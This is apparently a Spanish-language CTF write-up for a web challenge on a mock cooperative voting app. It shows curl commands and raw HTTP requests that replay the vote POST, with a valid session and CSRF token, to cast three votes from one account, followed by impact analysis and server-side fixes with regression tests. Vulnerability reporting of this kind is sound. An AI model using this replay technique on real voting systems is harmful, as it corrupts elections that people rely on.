# Reporte — Reto 39: «Un voto por ronda: Candil Asamblea» (WEB, 150 pts)

- Reto: `https://ctf.vdp.do/vdp/challenges/41`
- Copia del grupo: `https://709968f96211.vpd.do`
- Fecha de prueba: 21 de diciembre de 2026, 09:49–09:53 (hora de la salida del servidor)
- Cuenta de prueba: `afiliada@candil-asamblea.test` / `Farol-de-Papel-2027` (afiliación `CA-0417`, Mariana Ocampo Henao, Colectivo Teatral La Lumbre)
- Marca/flag obtenida: `VDP{lote6_w11_8t1z3mifdov8vg}`

**Resumen**

La regla del Art. 5 del reglamento («Un voto por ronda») se enforza solo en la interfaz: tras votar, `GET /boleta` pasa a `data-boleta-estado="emitida"` y `/static/boleta.js` deshabilita el botón/evita el doble envío en el navegador. El servidor acepta cualquier número de `POST /rondas/<id>/votos` para la misma afiliación en la misma ronda, con sesión y CSRF válidos, sin consultar votos previos ni imponer restricción única en la base de datos. Reenviando una vez la petición legítima registré dos votos para `CA-0417` en la ronda 2 (`CA-R2-0030`, `CA-R2-0031`); desde una segunda sesión de la misma cuenta y con nuevo `_csrf` aceptó un tercero con la propuesta contraria (`CA-R2-0032`). Con dos o más votos de la misma afiliación, `/rondas/2/constancia` muestra la observación de escrutinio y la marca del reto: `VDP{lote6_w11_8t1z3mifdov8vg}`. Esto compromete una votación vinculante de 48 afiliaciones (12 juntas) que decide el proyecto bandera del Fondo Común 2027 por **$48.000.000 COP**: una cuenta puede inflar el conteo, cambiar de propuesta y falsear la participación.

**Pasos para reproducir**

Preparación (solo copia del grupo, sin fuerza bruta ni terceros):

```bash
TARGET="https://709968f96211.vpd.do"
WORKDIR="$HOME/Documents/Havkaton/reto39"; mkdir -p "$WORKDIR"; cd "$WORKDIR"
```

1. Login legítimo con el formulario de `/ingresar` (Flujo CSRF normal):

```bash
rm -f cookies.txt
CSRF=$(curl -sk -c cookies.txt "$TARGET/ingresar" | grep -o 'name="_csrf" value="[^"]*"' | sed 's/.*value="//;s/"//')
curl -sk -i -c cookies.txt -b cookies.txt -X POST "$TARGET/ingresar" \
  --data-urlencode "_csrf=$CSRF" --data-urlencode "correo=afiliada@candil-asamblea.test" \
  --data-urlencode "clave=Farol-de-Papel-2027"
# HTTP/2 303; location: /boleta; set-cookie: candil_sesion=...; HttpOnly; Secure; SameSite=Lax
```

La cookie firmada por Flask decodifica `{"_csrf":"...","_permanent":true,"uid":3}` (sesión de `CA-0417`).

2. Estado legítimo previo: `GET /boleta` ofrece el formulario (`data-boleta-estado="disponible"`, `action="/rondas/2/votos"`) con token `_csrf=ThkWujdgqctTHgrRfZrZYGo04pt6veaSQT-uz1L16gA`, `afiliacion=CA-0417`, propuestas `P-21` y `P-22`. La constancia inicial da `data-registros="0"` y `data-sin-registros`; el conteo público de `/rondas/2/resultados` da 29 votos (P-21: 16; P-22: 13), padrón 48, participación 60,4 %. El único control anti-duplicado es cliente, en `/static/boleta.js` (líneas 1–22): en `form.addEventListener("submit", ...)` marca `data-enviada="1"`, hace `ev.preventDefault()` y deshabilita `[data-emitir]`; nada de eso afecta a un POST directo con `curl`.

3. Voto legítimo (primera petición). Petición HTTP exacta:

```http
POST /rondas/2/votos HTTP/2
Host: 709968f96211.vpd.do
Cookie: candil_sesion=eyJfY3NyZiI6IlRoa1d1amRncWN0VEhnclJmWnJaWUdvMDRwdDZ2ZWFTUVQtdXoxTDE2Z0EiLCJfcGVybWFuZW50Ijp0cnVlLCJ1aWQiOjN9.ayk8dA.XP7nOw_8bjCmOTBRyixCbXFOntY
Content-Type: application/x-www-form-urlencoded

_csrf=ThkWujdgqctTHgrRfZrZYGo04pt6veaSQT-uz1L16gA&afiliacion=CA-0417&propuesta=P-21
```

Respuesta exacta:

```http
HTTP/2 303 
cache-control: no-store
content-type: text/html; charset=utf-8
date: Mon, 21 Dec 2026 14:51:04 GMT
location: /boleta
server: gunicorn
set-cookie: candil_sesion=.eJwNzDEOgjAUgOGrNG8GA2IY2IiDDi4iiRFDSIVHQaCFR8sg4VQewYvZ6Uv-4V-hKGeqIYK06e7mXYmp1OlZUFJnlD1OyjuMOlyQ366paz7-xQ9FDA4Udc_nBmeIniswbQHV2Z4atiit2GSw-n0ZoWhnTbxSrFSSYW8ZRlIvLjWyY-wme9fzAm8H-Zbb64g0cInSDjUZdMC0FUTB9gewVzhl.ayk82A.C3sdxwQlCsKrPvmgRzxiyIGgJ8; Expires=Mon, 21 Dec 2026 17:51:04 GMT; Secure; HttpOnly; Path=/; SameSite=Lax
vary: Cookie

<!doctype html><html lang=en><title>Redirecting...</title><p>...<a href="/boleta">/boleta</a>
```

(Las demás cabeceras de seguridad de la app —CSP, COOP, `x-frame-options: DENY`, `x-content-type-options: nosniff`, `referrer-policy: no-referrer`, `permissions-policy`, `cross-origin-opener-policy`— son idénticas en ambos POST; `content-length: 201`.)

Al seguir con `GET /boleta`, la UI legítima se cierra:

```html
<p class="notice notice-ok" role="status">Tu voto quedó registrado con el comprobante CA-R2-0030.</p>
<section class="wrap narrow-lg" data-page="boleta" data-boleta-estado="emitida">
  ...
  <h2>Ya participaste en la ronda 2</h2>
  <p>Tu voto quedó registrado el 21 de diciembre de 2026, 9:51 a. m. con el comprobante
  <code data-comprobante>CA-R2-0030</code>. Cada afiliación vota una sola vez por ronda (reglamento, art. 5).</p>
  ...
  <button class="btn btn-primary btn-lg" type="button" disabled>Voto emitido</button>
```

4. Exploit mínimo: reenviar tal cual el POST anterior con la misma sesión y el mismo `_csrf` después de que `/boleta` dice «Voto emitido»:

```bash
curl -sk -D vote2_headers.txt -c cookies.txt -b cookies.txt -X POST "$TARGET/rondas/2/votos" \
  --data-urlencode "_csrf=ThkWujdgqctTHgrRfZrZYGo04pt6veaSQT-uz1L16gA" \
  --data-urlencode "afiliacion=CA-0417" --data-urlencode "propuesta=P-21"
```

```http
POST /rondas/2/votos HTTP/2
Host: 709968f96211.vpd.do
Cookie: candil_sesion=.eJwNzDEOgjAUgOGrNG8GA2IY2IiDDi4iiRFDSIVHQaCFR8sg4VQewYvZ6Uv-4V-hKGeqIYK06e7mXYmp1OlZUFJnlD1OyjuMOlyQ366paz7-xQ9FDA4Udc_nBmeIniswbQHV2Z4atiit2GSw-n0ZoWhnTbxSrFSSYW8ZRlIvLjWyY-wme9fzAm8H-Zbb64g0cInSDjUZdMC0FUTB9gewVzhl.ayk82A.C3sdxwQlCsKrPvmgRzxiyIGgJ8
Content-Type: application/x-www-form-urlencoded

_csrf=ThkWujdgqctTHgrRfZrZYGo04pt6veaSQT-uz1L16gA&afiliacion=CA-0417&propuesta=P-21
```

Respuesta: `HTTP/2 303`, `location: /boleta`, `date: Mon, 21 Dec 2026 14:51:12 GMT`, `set-cookie: candil_sesion=.eJytzjsOgkAUheGtTG4NBsRQ0BELLWxEEiOGkBEuAwIzMA8KCatyCW7McQ9Wf3KKL2eBolSyhgjSpruaZ8WmUqdHJpM6k9ntILzdqMMZ6eWcuubln_yQxeBAUfdUNaggui9AtA2Izu6pIbPQgkwGq8-bSGSt0pJWgpSCE-xthlGKB-UayT52k63reYG3gXx1_gD5Pyi390aUA-XILailQQdMW0EUrF9C51Cq.ayk84A.HP_pHkgnYAbGSd2lZK8_AmjIrGg`, cuerpo de redirección a `/boleta`. Tras el reenvío, `GET /boleta` muestra dos avisos (`CA-R2-0030` y `CA-R2-0031`). `GET /rondas/2/constancia` devuelve `data-registros="2"` con filas `CA-R2-0030` (9:51:04, P-21, Boleta web) y `CA-R2-0031` (9:51:12, P-21, Boleta web), más:

```html
<div class="observacion" role="alert" data-observacion>
  <h2>Observación de escrutinio</h2>
  <p>Esta constancia registra <strong>2 votos de la misma afiliación</strong> en la ronda 2.
     El reglamento admite uno por ronda (art. 5): la mesa electoral revisará estos registros antes del escrutinio.</p>
  <p class="observacion__codigo-label">Código de la incidencia para la mesa electoral</p>
  <p class="observacion__codigo"><code data-marca>VDP{lote6_w11_8t1z3mifdov8vg}</code></p>
</div>
```

`GET /rondas/2/resultados` sube de 29 a 31 votos (P-21 16→18, P-22 13; participación 60,4 %→64,6 %).

5. Segunda sesión y cambio de propuesta. Nueva cookie jar y login con la misma cuenta: `/boleta` ya muestra `data-boleta-estado="emitida"`, comprobante `CA-R2-0030` y ningún formulario. El nuevo `_csrf` (payload de cookie: `{"_csrf":"lvfgsPpawW4nxcc53qyQv1GkOcQX_IR2gu8ahq4ZeLw","_permanent":true,"uid":3}`) se envía con la propuesta contraria:

```http
POST /rondas/2/votos HTTP/2
Host: 709968f96211.vpd.do
Cookie: candil_sesion=eyJfY3NyZiI6Imx2ZmdzUHBhd1c0bnhjYzUzcXlRdjFHa09jUVhfSVIyZ3U4YWhxNFplTHciLCJfcGVybWFuZW50Ijp0cnVlLCJ1aWQiOjN9.ayk9LQ.0tnnDt6NDmvnS5wlAzr3RCDl99s
Content-Type: application/x-www-form-urlencoded

_csrf=lvfgsPpawW4nxcc53qyQv1GkOcQX_IR2gu8ahq4ZeLw&afiliacion=CA-0417&propuesta=P-22
```

Respuesta `HTTP/2 303`, `location: /boleta`. `constancia` pasa a `data-registros="3"` con `CA-R2-0032` (9:52:47, P-22 · Cine bajo los faroles, Boleta web), «Esta constancia registra **3 votos de la misma afiliación** en la ronda 2» y la misma `data-marca`. Resultado final: 32 votos de 48 (P-21 18, P-22 14; 66,7 %). La misma cuenta no solo repitió el voto: también emitió uno por la propuesta contraria después de haber votado.

Controles negativos y contraste legítimo/explotado:

- Antes de votar: constancia `data-registros="0"`, boleta `data-boleta-estado="disponible"`; tras el primer voto legítimo: boleta `data-boleta-estado="emitida"`, un solo comprobante `CA-R2-0030`, botón `disabled` y sin formulario. El servidor sí conoce el estado «ya participó» al renderizar `GET /boleta`.
- El endpoint `POST /rondas/2/votos` no aplica esa comprobación: el reenvío (misma sesión/CSRF) devolvió `303` y creó `CA-R2-0031`; una sesión nueva con nuevo CSRF y otra propuesta devolvió `303` y creó `CA-R2-0032` (el `_csrf` es estable por sesión y válido después de votar).
- CSRF sí está protegido: `POST /rondas/2/votos` con `_csrf=invalido` y sesión de `CA-0417` devolvió `HTTP/2 400` (`<title>Solicitud no válida · Candil Asamblea</title>`). El fallo es la ausencia de la regla de negocio en el servidor, no el token ni la sesión.
- Alcance y datos de prueba: todo contra la copia del grupo (`709968f96211.vpd.do`) y la cuenta `CA-0417` del reto; sin tocar otros grupos, la plataforma del CTF ni otras afiliaciones.

**Impacto**

- **Integridad de una votación vinculante:** la ronda 2 decide el proyecto bandera del Fondo Común 2027 con **$48.000.000 COP** y 48 afiliaciones (12 juntas). Una sola cuenta autenticada puede emitir N votos reenviando `POST /rondas/2/votos` sin romper CSRF ni contraseña. En la prueba, `CA-0417` pasó de 1 a 3 votos (dos P-21 y uno P-22) y el total de 29 a 32, alterando participación (60,4 %→66,7 %) y correlación de fuerzas. Repitiendo el POST N veces sobre una propuesta se vuelca la urna con una sola cuenta.
- **Varios artículos del reglamento vulnerados:** Art. 5 (un voto por ronda; no se cambia ni repite «aunque se ingrese desde otra sesión, otra pestaña u otro dispositivo»), Art. 4 (boleta personal) y Art. 8 (conteo y participación dejan de corresponder a un padrón único: 32 votos con 30 votantes únicos; con reenvío masivo se supera el padrón de 48). 
- **Constancia y acta contaminadas:** la constancia de la afiliación muestra varios comprobantes consecutivos (`CA-R2-0030/0031/0032`) y una observación; la mesa electoral no puede saber cuál voto es el legítimo. Si la urna no deduplica por afiliación, el acta de escrutinio es incorrecta; si lo hace tarde, la votación queda impugnable y la regla no tiene garantía técnica.
- **Riesgo reputacional/legal:** la plataforma se presenta como mecanismo de deliberación democrática de juntas culturales; alterar silenciosamente el Fondo Común 2027 con una cuenta comporta riesgo de fraude electoral e impugnación.
- **Automatizable y trivial:** no necesita navegador ni ingeniería inversa; `curl` con cookie y CSRF repite el voto. El único freno es JavaScript cliente que el atacante controla.

**Remediación sugerida**

Causa raíz: la regla «una afiliación, un voto por ronda» se implementó como presentación en `GET /boleta` (oculta el formulario) y en `/static/boleta.js` (deshabilita el botón), pero no como invariante en el handler de `POST /rondas/<int:ronda_id>/votos` (Flask/gunicorn). El servidor debe ser la autoridad y garantizar la unicidad de forma atómica.

1. Comprobar e insertar en una sola transacción en el handler del POST:

```python
with db.begin():
    ronda = Ronda.query.filter_by(id=ronda_id).with_for_update().first()
    if not ronda or ronda.estado != "abierta":
        abort(403, "La ronda no está abierta")
    # afiliacion_id SIEMPRE derivada de la sesión (uid), no del campo oculto del form
    if Voto.query.filter_by(ronda_id=ronda_id, afiliacion_id=sesion_afiliacion_id).with_for_update().first():
        abort(409, "Ya votaste en esta ronda")  # sin comprobante nuevo ni flash de éxito
    voto = Voto(ronda_id=ronda_id, afiliacion_id=sesion_afiliacion_id, propuesta_id=propuesta_id)
    db.session.add(voto); db.session.flush()  # comprobante solo si el insert prospera
```

Además, imponer en base de datos `ALTER TABLE votos ADD CONSTRAINT uq_votos_ronda_afiliacion UNIQUE (ronda_id, afiliacion_id);` y capturar `IntegrityError` → `409`. El `UNIQUE` es imprescindible para la carrera de dos POST concurrentes (dos pestañas/script), que el JS cliente no puede impedir.

2. No confiar en `afiliacion` del POST: validar que coincide con la sesión o ignorarlo y usar `uid`/sesión firmada. Mantener `boleta.js` solo como UX.

3. Respuesta duplicada sin efectos: `409`/`403`, sin incrementar contadores, sin comprobante nuevo y sin mensaje «Tu voto quedó registrado». La constancia conserva el primer registro; el conteo calcula `COUNT(DISTINCT afiliacion_id)` ≤ padrón y participación ≤ 100 %.

4. Pruebas de regresión (pytest/Flask test client o integración HTTP; todas deben pasar):

- `test_primer_voto_crea_un_registro`: login `CA-0417`, POST → `303`, 1 fila `(ronda=2, afiliacion=CA-0417)`, constancia `data-registros="1"` sin `data-observacion`.
- `test_reenvio_identico_rechazado`: reenviar la petición capturada (misma cookie/CSRF) → `409`/`403`, sigue 1 fila, sin nuevo `data-registro`/comprobante; el conteo de resultados no cambia.
- `test_reenvio_concurrente_solo_una_insercion`: 10 POST idénticos en paralelo → exactamente 1 éxito y 9 rechazos; `COUNT(*) WHERE ronda_id=2 AND afiliacion_id=CA-0417` = 1; sin comprobantes duplicados/huecos.
- `test_segunda_sesion_rechazada`: cookie jar nueva, nuevo `_csrf`, POST con `P-22` → rechazado; constancia conserva solo el primer voto y la propuesta original.
- `test_cambio_de_propuesta_rechazado`: tras `P-21`, POST con `P-22` → rechazado; constancia conserva `P-21`.
- `test_ronda_cerrada_no_recibe_votos`: POST a `/rondas/1/votos` (cerrada) → `403`/`409`, sin inserción.
- `test_afiliacion_no_coincide_con_sesion`: `afiliacion=CA-9999` con sesión de `CA-0417` → rechazado; no se registra voto de otra afiliación. 
- `test_invariantes_de_conteo`: por ronda, `COUNT(*)` = `COUNT(DISTINCT afiliacion_id)` ≤ 48 y participación ≤ 100 %.

5. Verificación post-despliegue: repetir el `curl` de reenvío: el primer voto crea un solo comprobante y el segundo devuelve `409`/`403` sin flash ni comprobante; `/rondas/2/constancia` permanece `data-registros="1"` sin `data-observacion`; el conteo no se incrementa con el reenvío. Repetir con 10 peticiones concurrentes y verificar en BD una única fila.

**Referencias**

- Reto 39 «Un voto por ronda: Candil Asamblea» — `https://ctf.vdp.do/vdp/challenges/41` (enunciado, alcance, pistas 1–2).
- Reglamento de la copia — `https://709968f96211.vpd.do/reglamento` (Arts. 4, 5 y 8).
- Endpoint vulnerable — `POST https://709968f96211.vpd.do/rondas/2/votos` (Flask/gunicorn; cookie firmada `candil_sesion`).
- Control cliente insuficiente — `https://709968f96211.vpd.do/static/boleta.js` (líneas 1–22).
- Evidencia y marca — `GET https://709968f96211.vpd.do/rondas/2/constancia` (`data-registros="3"`, `CA-R2-0030/0031/0032`, `data-observacion`, `data-marca` = `VDP{lote6_w11_8t1z3mifdov8vg}`).
- Conteo público — `GET https://709968f96211.vpd.do/rondas/2/resultados` (antes 29 / 16 / 13; después 32 / 18 / 14).
- CWE-841 (Improper Enforcement of Behavioral Workflow) y CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization).
